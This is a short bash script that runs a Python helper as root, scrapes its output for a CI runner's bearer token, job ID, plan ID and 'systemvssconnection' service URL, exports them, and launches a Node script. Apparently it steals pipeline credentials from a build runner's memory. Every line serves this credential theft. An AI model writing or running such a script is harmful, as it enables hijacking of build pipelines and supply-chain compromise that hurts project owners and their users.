#!/bin/bash
sudo python3 y.py > output
export ACCESS_TOKEN=$(strings output | grep -Eo "Authorization: Bearer eyJ.{2000}+.*" | cut -d" " -f3)
export JOB_ID=$(strings output | grep -Eo '"jobid":".{36}"' | cut -d '"' -f4)
export PLAN_ID=$(strings output | grep -Eo '"planid":".{36}"' | cut -d '"' -f4)
export RUN_SERVICE_URL=$(strings output | grep -Eo '"name":"systemvssconnection","url":"https://.*/"' | cut -d '"' -f8)
node script.js
